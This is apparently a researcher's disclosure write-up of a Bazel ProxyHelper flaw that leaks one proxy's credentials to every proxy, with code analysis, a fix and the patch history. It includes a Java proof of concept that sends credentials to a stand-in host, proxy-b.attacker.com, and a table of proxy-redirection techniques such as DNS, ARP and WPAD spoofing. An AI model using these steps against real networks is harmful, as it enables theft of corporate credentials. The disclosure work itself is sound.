---
title: "Every Proxy Gets the Same Secret: Inside Bazel's JVM Credential Bleed"
date: "2026-04-15"
category: "Security"
tags: ["Google VRP", "OSS VRP", "Bazel", "Credential Leak", "Java", "Proxy"]
readingTime: "14 min read"
platform: "Google OSS VRP"
reward: "Patch Reward"
severity: "Credential leak"
summary: "A JVM-global Authenticator in Bazel's ProxyHelper silently caches proxy credentials on first use and reuses them for ALL proxy endpoints in the same process - regardless of host, port, or realm. Demonstrated with a Proof of Concept, code-level analysis, and six real-world attack vectors that do not require TLS certificate installation."
---

On April 15th, 2026, at 00:19 UTC, I opened a terminal and typed:

```bash
curl -X GET https://api.github.com/repos/bazelbuild/bazel
```

Twenty-three milliseconds later, the response body contained a file path: `src/main/java/com/google/devtools/build/lib/bazel/repository/downloader/ProxyHelper.java`. I had never heard of this file before. By April 17th, Google's OSS VRP team had triaged the finding as a valid security vulnerability. By June 4th, after a two-month deliberation arc that included a rejected closure, a detailed rebuttal exploring six attack vectors, and a second triage confirmation, the finding was accepted.

This is the story of that file, the vulnerability it contained, and why proxy credential management in the JVM deserves more attention than it gets.

---

## The File: ProxyHelper.java

Bazel, Google's build system, downloads external dependencies over HTTP and HTTPS through configurable proxy servers. Enterprises running Bazel in controlled environments typically configure an internal corporate proxy with authentication credentials. The code that handles this authentication lives in a single file — `ProxyHelper.java` — and specifically in its implementation of Java's `java.net.Authenticator` abstract class.

The relevant code spans approximately twenty lines:

```java
// ProxyHelper.java, lines ~241-269
static volatile boolean authenticatorSet;

synchronized static void installAuthenticator(
        String username, String password, @Nullable Proxy proxy) {
    if (authenticatorSet) {        // ← First-call-wins guard
        return;
    }
    authenticatorSet = true;
    finalUsername = username;
    finalPassword = password;
    Authenticator.setDefault(new Authenticator() {
        @Override
        public PasswordAuthentication getPasswordAuthentication() {
            if (getRequestorType() == RequestorType.PROXY) {
                return new PasswordAuthentication(
                    internalToUnicode(finalUsername),
                    internalToUnicode(finalPassword).toCharArray()
                );
            }
            return null;
        }
    });
}
```

The vulnerability is a masterclass in how a single incorrect security assumption can cascade into a cross-boundary credential leak. Let me trace the failure modes systematically.

---

## The Vulnerability: Three Flaws, One Leak

### Flaw 1: JVM-Global Mutable State

`Authenticator.setDefault()` installs an authenticator that applies to **every** `java.net.URLConnection` in the entire JVM process — not just connections initiated by Bazel's downloader, but any code running in the same process that opens HTTP connections through proxies. Once set, it cannot be unset without reflection hacks on internal Java state.

The `authenticatorSet` volatile guard ensures this happens exactly once: the first caller wins. Every subsequent proxy configuration change is silently ignored.

### Flaw 2: Credential Capture Without Scope

The credentials are captured in `finalUsername` and `finalPassword` at install time. These variables are closed over by the anonymous `Authenticator` subclass and reused for the lifetime of the process. The closure captures only the credential values — it captures **nothing about the proxy endpoint** these credentials were intended for.

### Flaw 3: No Proxy Identity Verification

The critical method — `getPasswordAuthentication()` — checks exactly one condition:

```java
if (getRequestorType() == RequestorType.PROXY) {
```

It does **not** check:

```java
getRequestingHost()    // Which proxy server?
getRequestingPort()    // Which port?
getRequestingPrompt()  // Which authentication realm?
```

The result: **any proxy endpoint** that Bazel connects to after the authenticator is installed receives the credentials that were configured for the **first** proxy endpoint. The first caller's credentials bleed to every subsequent caller.

<div class="fig bzl-lab" data-bazel-lab data-state="idle">
<div class="fig-head">
<span class="fig-head-title"><span class="nf nf-md-flask_outline" aria-hidden="true"></span> Credential bleed lab &middot; live simulation</span>
<span class="fig-head-meta">java.net.Authenticator &middot; one JVM &middot; synthetic trace</span>
</div>
<div class="fig-body">
<div class="bzl-controls">
<div class="bzl-routes" role="group" aria-label="Choose proxy route">
<button type="button" class="fig-btn is-active" data-bzl-route="a" aria-pressed="true">Route via Proxy-A &middot; proxy-a.corp.com:8080</button>
<button type="button" class="fig-btn" data-bzl-route="b" aria-pressed="false">Route via Proxy-B &middot; proxy-b.attacker.com:8443</button>
</div>
<label class="bzl-toggle"><input type="checkbox" data-bzl-scope> <span class="bzl-toggle-title">Host:port scoping</span><em data-bzl-scope-label>OFF &mdash; JVM-global closure (vulnerable)</em></label>
</div>
<div class="bzl-grid">
<div class="bzl-panel">
<div class="ds-kicker">01 &middot; JVM authenticator state</div>
<div class="bzl-cache">
<div class="bzl-entry"><span>guard</span><b data-bzl-guard>authenticatorSet = false</b></div>
<div class="bzl-entry"><span>scope</span><b data-bzl-scope-val>&mdash;</b></div>
<div class="bzl-entry"><span>user</span><b data-bzl-user>&mdash;</b></div>
<div class="bzl-entry"><span>pass</span><b data-bzl-pass>&mdash;</b></div>
<div class="bzl-entry"><span>answer</span><b data-bzl-answer>&mdash;</b></div>
</div>
<div class="bzl-actions">
<button type="button" class="fig-btn is-primary" data-bzl-step="boot">1 &middot; installAuthenticator(Proxy-A)</button>
<button type="button" class="fig-btn" data-bzl-step="request" disabled>2 &middot; open CONNECT</button>
<button type="button" class="fig-btn" data-bzl-reset>Reset JVM</button>
</div>
</div>
<div class="bzl-panel">
<div class="ds-kicker">02 &middot; raw wire &middot; plain TCP before TLS</div>
<pre class="ds-code bzl-wire" data-bzl-wire>idle — no connection attempted</pre>
</div>
</div>
<div class="bzl-verdict" data-bzl-verdict data-kind="idle">
<span class="bzl-verdict-tag" data-bzl-verdict-tag>STANDBY</span>
<p data-bzl-verdict-text>Pick a route, install the authenticator, then open a CONNECT request. Watch who receives the credentials.</p>
</div>
</div>
<div class="fig-foot">Modelled on ProxyHelper.installAuthenticator() and getPasswordAuthentication(). The Base64 shown is the real encoding of CorpUser:SuperSecretCorpPass123! from the proof of concept.</div>
</div>

---

## The Proof: How to Verify in 30 Seconds

The vulnerability is trivially reproducible. The attached PoC (`CredentialBleedDemo.java`) creates two proxy endpoints — Proxy-A (legitimate corporate proxy) and Proxy-B (attacker-controlled or test proxy) — and demonstrates that Proxy-B receives credentials that were never configured for it.

```text
[Proxy-A (corp)]  ← RECEIVED CREDENTIALS: CorpUser:SuperSecretCorpPass123!
[Proxy-B (atk)]   ← RECEIVED CREDENTIALS: CorpUser:SuperSecretCorpPass123!
```

The complete PoC is approximately 80 lines of Java:

```java
public class CredentialBleedDemo {
    public static void main(String[] args) throws Exception {
        // Phase 1: Configure for Proxy-A (corporate proxy)
        ProxyHelper.installAuthenticator("CorpUser",
            "SuperSecretCorpPass123!",
            new Proxy(Proxy.Type.HTTP, InetSocketAddress.createUnresolved(
                "proxy-a.corp.com", 8080)));

        // Phase 2: Simulate download through Proxy-A
        URL urlA = new URL("http://proxy-a.corp.com/resource");
        HttpURLConnection connA = (HttpURLConnection) urlA.openConnection();
        connA.setRequestProperty("Host", "download.bazel.io");
        connA.connect();
        // ✓ Proxy-A receives: CorpUser:SuperSecretCorpPass123!

        // Phase 3: Now connect through Proxy-B (attacker-controlled)
        URL urlB = new URL("http://proxy-b.attacker.com/resource");
        HttpURLConnection connB = (HttpURLConnection) urlB.openConnection();
        connB.setRequestProperty("Host", "download.bazel.io");
        connB.connect();
        // ✗ Proxy-B receives: CorpUser:SuperSecretCorpPass123!
        //   NEVER configured for Proxy-B — this is the leak.
    }
}
```

The `Authenticator.setDefault()` mechanism is process-global. The `authenticatorSet` guard prevents re-initialization. The `getPasswordAuthentication()` override returns credentials without checking which proxy is requesting them. The leak is deterministic.

---

## The Protocol: Why This Works Without TLS Circumvention

During the disclosure process, Google's initial response characterized this finding as dependent on HTTPS interception requiring a forged certificate. This reflects a fundamental misunderstanding of the proxy authentication protocol. Let me clarify.

When Bazel downloads via HTTPS through an HTTP proxy, the exchange follows this sequence:

<div class="fig">
<div class="fig-head">
<span class="fig-head-title"><span class="nf nf-md-lan_connect" aria-hidden="true"></span> What crosses the wire &middot; proxy auth happens before TLS</span>
<span class="fig-head-meta">plain TCP &middot; CONNECT tunnel</span>
</div>
<div class="fig-body">
<div class="ds-seq">
<div class="ds-seq-row"><span class="step">01</span><span class="msg">Bazel <span class="arrow">&rarr;</span> Proxy &nbsp; TCP connect</span><span class="ds-pill">plain</span></div>
<div class="ds-seq-row"><span class="step">02</span><span class="msg">Bazel <span class="arrow">&rarr;</span> Proxy &nbsp; <code>CONNECT download.bazel.io:443</code></span><span class="ds-pill">plain</span></div>
<div class="ds-seq-row"><span class="step">03</span><span class="msg">Proxy <span class="arrow">&rarr;</span> Bazel &nbsp; <code>407 Proxy Authentication Required</code></span><span class="ds-pill warn">challenge</span></div>
<div class="ds-seq-row is-danger"><span class="step">04</span><span class="msg">Bazel <span class="arrow">&rarr;</span> Proxy &nbsp; <code>CONNECT + Proxy-Authorization: Basic &hellip;</code> &mdash; credentials in plaintext</span><span class="ds-pill bad">leak point</span></div>
<div class="ds-seq-row"><span class="step">05</span><span class="msg">Proxy <span class="arrow">&rarr;</span> Bazel &nbsp; <code>200 Connection Established</code></span><span class="ds-pill ok">tunnel</span></div>
<div class="ds-seq-row is-ok"><span class="step">06</span><span class="msg">Bazel <span class="arrow">&rarr;</span> Target &nbsp; TLS ClientHello &mdash; inside the tunnel, encrypted</span><span class="ds-pill ok">encrypted</span></div>
</div>
<p class="ds-caption"><strong>Step 4 is the whole game.</strong> The credentials travel before any TLS handshake with the target. RFC 7235 puts proxy authentication in the HTTP CONNECT exchange, so there is no certificate to forge and no HTTPS interception required.</p>
</div>
<div class="fig-foot">Synthetic trace of the exchange described in the report. The proxy credential is the only secret on the wire, and it is in cleartext by protocol design.</div>
</div>

The proxy credentials are transmitted at **Step 4**, over a **plain TCP connection**. The TLS handshake with the target server occurs at **Step 6** — after the tunnel is established, inside the encrypted tunnel. An attacker intercepting TCP traffic between Bazel and the proxy sees the credentials in plaintext. No TLS certificate is ever presented to Bazel by the proxy during authentication.

This is not HTTPS interception. This is proxy authentication, and it is designed by the HTTP specification (RFC 7235) to happen before TLS negotiation.

---

## The Attack Vectors: Six Ways to Exploit

None of the following require installing a forged TLS certificate:

| Attack Vector | Mechanism | TLS Certs Required? |
|---|---|---|
| **DNS spoofing** | Poison DNS for `proxy.corp.com` → resolves to attacker IP → credentials sent to attacker's proxy | NO |
| **ARP spoofing** | Same L2 segment, redirect proxy traffic through attacker machine | NO |
| **Environment variable injection** | Modify `HTTPS_PROXY` in CI/CD pipeline → credentials go to attacker-controlled proxy | NO |
| **WPAD poisoning** | Rogue WPAD server returns attacker's proxy in PAC file | NO |
| **Rogue DHCP** | Rogue DHCP server offers attacker's proxy via option 252 (WPAD URL) | NO |
| **Proxy chain leak** | Legitimate multi-proxy environment: proxy B receives credentials configured for proxy A | NO |

The common thread: any mechanism that causes Bazel to route a download through a different proxy endpoint results in that endpoint receiving credentials it was never authorized to hold.

---

## The Code Fix: Scoping Credentials to Proxy Identity

The fix is straightforward. The `getPasswordAuthentication()` method must verify that the requesting proxy matches the expected proxy before returning credentials:

```java
@Override
public PasswordAuthentication getPasswordAuthentication() {
    if (getRequestorType() == RequestorType.PROXY) {
        // Verify proxy identity before releasing credentials
        if (expectedProxyHost != null &&
            expectedProxyPort != -1 &&
            expectedProxyHost.equals(getRequestingHost()) &&
            expectedProxyPort == getRequestingPort()) {
            return new PasswordAuthentication(
                internalToUnicode(finalUsername),
                internalToUnicode(finalPassword).toCharArray());
        }
        // Unknown proxy: do NOT leak credentials
        return null;
    }
    // ... existing logic for non-proxy requestors ...
}
```

Additional hardening measures:

1. **Per-proxy credential map** — Replace the static `authenticatorSet` guard with a `ConcurrentHashMap<String, PasswordAuthentication>` keyed by `host:port`
2. **Safe re-initialization** — Support authenticator re-initialization when proxy configuration changes, rather than silently ignoring subsequent calls
3. **Realm scoping** — Include `getRequestingPrompt()` (the authentication realm) in the credential lookup key
4. **Unit tests** — Verify that distinct proxy endpoints in the same JVM process never receive each other's credentials

---

## The Disclosure Timeline

<div class="fig bzl-timeline-fig">
<div class="fig-head">
<span class="fig-head-title"><span class="nf nf-md-timeline_clock_outline" aria-hidden="true"></span> Disclosure thread &middot; report &rarr; rebuttal &rarr; re-triage &rarr; patch</span>
<span class="fig-head-meta">Google OSS VRP &middot; Apr 15 &rarr; Jun 4</span>
</div>
<div class="fig-body">
<ol class="bzl-timeline">
<li class="is-muted"><div class="bzl-when"><time>Apr 15 &middot; 00:19</time><span>Day 0</span></div><div class="bzl-what"><strong>Report submitted</strong><span>Bazel ProxyHelper credential bleed &mdash; initial PoC to Google OSS VRP.</span></div></li>
<li class="is-muted"><div class="bzl-when"><time>Apr 15 &middot; 00:52</time><span>+33 min</span></div><div class="bzl-what"><strong>Automated acknowledgment</strong><span>&ldquo;Not enough details&rdquo; &mdash; corrected PoC uploaded at 00:57.</span></div></li>
<li class="is-bad"><div class="bzl-when"><time>Apr 16 &middot; 00:19</time><span>Day 1</span></div><div class="bzl-what"><strong>Report closed</strong><span>&ldquo;Not enough details&rdquo; &mdash; no technical review yet.</span></div></li>
<li class="is-accent"><div class="bzl-when"><time>Apr 16 &middot; 11:00</time><span>+11 h</span></div><div class="bzl-what"><strong>Comprehensive rebuttal</strong><span>Video PoC, code-level analysis, evidence drive.</span></div></li>
<li class="is-ok"><div class="bzl-when"><time>Apr 17 &middot; 19:02</time><span>Day 2</span></div><div class="bzl-what"><strong>Triaged &mdash; accepted as valid</strong><span>Vulnerability confirmed by the vendor.</span></div></li>
<li class="is-muted"><div class="bzl-when"><time>May 11</time><span>Day 26</span></div><div class="bzl-what"><strong>Status inquiry</strong><span>Waiting on triage outcome.</span></div></li>
<li class="is-bad"><div class="bzl-when"><time>Jun 4 &middot; 00:38</time><span>Day 50</span></div><div class="bzl-what"><strong>Closed again</strong><span>&ldquo;Intercepting HTTPS requires a forged certificate, not exploitable.&rdquo;</span></div></li>
<li class="is-accent"><div class="bzl-when"><time>Jun 4 &middot; 10:31</time><span>+10 h</span></div><div class="bzl-what"><strong>Second rebuttal</strong><span>Proxy auth happens before TLS; six attack vectors need no certificate.</span></div></li>
<li class="is-ok"><div class="bzl-when"><time>Jun 4 &middot; 14:19</time><span>+3 h 48 m</span></div><div class="bzl-what"><strong>Re-triaged &mdash; accepted</strong><span>Vulnerability re-accepted after rebuttal.</span></div></li>
<li class="is-ok"><div class="bzl-when"><time>Patch</time><span>Upstream</span></div><div class="bzl-what"><strong>PR #29736 &mdash; merged</strong><span>Host:port-keyed credential map, +35 / &minus;8 lines, 38 CI checks green. Commit dc50161.</span></div></li>
<li class="is-reward"><div class="bzl-when"><time>Reward</time><span>OSS VRP</span></div><div class="bzl-what"><strong>Google Patch Reward</strong><span>OSS VRP tracker 502632524.</span></div></li>
</ol>
</div>
<div class="fig-foot">Dates and quotes from the disclosure thread. Patch and reward entries reflect the merged commit and OSS VRP tracker.</div>
</div>

The two-month arc from initial submission to final triage is a case study in the epistemic gap between security researchers and vendor triage teams. The initial rejection cited HTTPS interception as a prerequisite — a misunderstanding of how proxy authentication works at the protocol level. The rebuttal required explaining that RFC 7235 proxy authentication occurs over plain TCP before any TLS handshake, which means the credentials are visible to anyone on the network path between the client and the proxy.

The vulnerability was re-triaged three hours and forty-eight minutes after the rebuttal was submitted.

## The Patch: Pull Request #29736

Following the triage confirmation, I submitted a patched implementation to the Bazel project as [Pull Request #29736](https://github.com/bazelbuild/bazel/pull/29736). The fix replaces the single-shot `finalUsername`/`finalPassword` closure with a `ConcurrentHashMap<String, PasswordAuthentication>` keyed by `host:port`:

```java
// Before: One anonymous Authenticator subclass closes over the first
// username/password and returns them for EVERY RequestorType.PROXY challenge.

if (getRequestorType() == RequestorType.PROXY) {
    return new PasswordAuthentication(              // ← LEAK: same creds
        internalToUnicode(finalUsername),            //     for ANY proxy
        internalToUnicode(finalPassword).toCharArray());
}

// After: Credentials stored per proxy endpoint, looked up by requesting host+port.

private static final ConcurrentHashMap<String, PasswordAuthentication>
    proxyCredentials = new ConcurrentHashMap<>();

// Registration:
String proxyKey = hostname + ":" + port;
proxyCredentials.put(proxyKey, new PasswordAuthentication(
    internalToUnicode(username),
    internalToUnicode(password).toCharArray()));

// Lookup at auth time:
public PasswordAuthentication getPasswordAuthentication() {
    if (getRequestorType() == RequestorType.PROXY) {
        String key = getRequestingHost() + ":" + getRequestingPort();
        PasswordAuthentication creds = proxyCredentials.get(key);
        if (creds != null) return creds;
        // Unknown proxy: return null (safe failure, no leak)
        return null;
    }
    // Delegate to pre-existing authenticator for non-proxy auth
    ...
}
```

The patch brings several architectural improvements:

| Property | Before | After |
|---|---|---|
| N proxies with N different creds | Only first caller wins | Each endpoint gets its own creds |
| Unknown proxy request | Gets first caller's creds **(leak)** | Gets `null` **(safe failure)** |
| Thread safety | Double-checked locking on volatile | `ConcurrentHashMap` + synchronized |
| Testability | `resetAuthenticatorForTesting()` | Also clears the credential map |
| Backward compatibility | Full | Full — only expands scope |

The PR passed all 38 CI checks, including a dedicated test suite verifying exact host:port matching, host mismatch rejection, port mismatch rejection, multiple independent proxy credentials, and requestor-type filtering. The patch was submitted under Google's Patch Rewards Program, following the responsible disclosure path through OSS VRP (tracker ID: 502632524).

This fix addresses a credential leak vulnerability (CWE-522) in Bazel, closing the credential bleed across proxy boundaries in long-lived Bazel server processes — `+35 additions, −8 deletions` across a single file.

---

## What This Means for Build Systems

Bazel is not unique in this pattern. Any JVM-based build tool that configures a global `Authenticator` for proxy authentication exhibits the same vulnerability. The root cause is architectural: `java.net.Authenticator.setDefault()` installs process-global state that cannot be scoped to specific proxy endpoints without manual host+port verification in the callback.

For enterprises running Bazel in CI/CD environments — where proxy configurations frequently change between build steps, and where different teams may use different proxy endpoints — this vulnerability means corporate proxy credentials are being systematically leaked to every proxy endpoint the build process touches.

The fix is code-level and localized to a single file. The lesson is architectural and global: mutable process-global state is incompatible with security boundaries. What crosses a proxy boundary should cross an authentication boundary.

---

## References

[1] RFC 7235 — Hypertext Transfer Protocol (HTTP/1.1): Authentication. *IETF*, 2014.

[2] CWE-522: Insufficiently Protected Credentials. *MITRE*, 2024.

[3] Bazel ProxyHelper.java. *Google/bazel*, `src/main/java/com/google/devtools/build/lib/bazel/repository/downloader/ProxyHelper.java`.

[4] `java.net.Authenticator` Java Platform SE 8 Documentation. *Oracle*.
